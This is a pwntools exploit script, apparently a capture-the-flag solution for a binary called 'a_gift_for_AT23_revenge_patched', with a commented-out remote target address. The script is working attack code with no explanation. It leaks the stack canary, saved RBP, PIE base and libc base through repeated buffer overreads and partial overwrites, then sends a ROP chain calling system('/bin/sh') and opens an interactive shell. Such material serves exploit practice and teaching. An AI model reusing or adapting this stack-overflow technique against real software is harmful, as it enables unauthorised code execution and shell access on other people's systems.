from pwn import *

libc = ELF('./libc.so.6')

p = process('./a_gift_for_AT23_revenge_patched')
# p = remote('62.171.183.36', 30012)

payload = b'A' * 25
p.sendafter(b'> ', payload)

p.recvuntil(b'A' * 25)
canary = u64(b'\x00' + p.recv(7))
log.success(f'Canary : {hex(canary)}')

rbp = u64(p.recv(6) + b'\x00\x00')
log.success(f'RBP : {hex(rbp)}')

payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp)
payload += b'\xab'

p.sendafter(b'> ', payload)

p.sendafter(b'> ', b'A' * 40)

p.recvuntil(b'A' * 40)
pie = u64(p.recv(6) + b'\x00\x00') - 0x12b0
log.success(f'PIE : {hex(pie)}')

payload = b'\x00' * 0x18
payload += p64(canary)
payload += p64(rbp + 0xc0)
payload += b'\x2d'

p.sendafter(b'> ', payload)

p.send(b'A' * 24)

p.recvuntil(b'A' * 24)
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a758
log.success(f'Libc Base : {hex(libc.address)}')

payload = p64(libc.address + 0x3d61d)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.symbols['system'])
payload += p64(canary)
payload += p64(rbp + 0x98)
payload += p64(pie + 0x12a0)

p.sendafter(b'> ', payload)

p.interactive()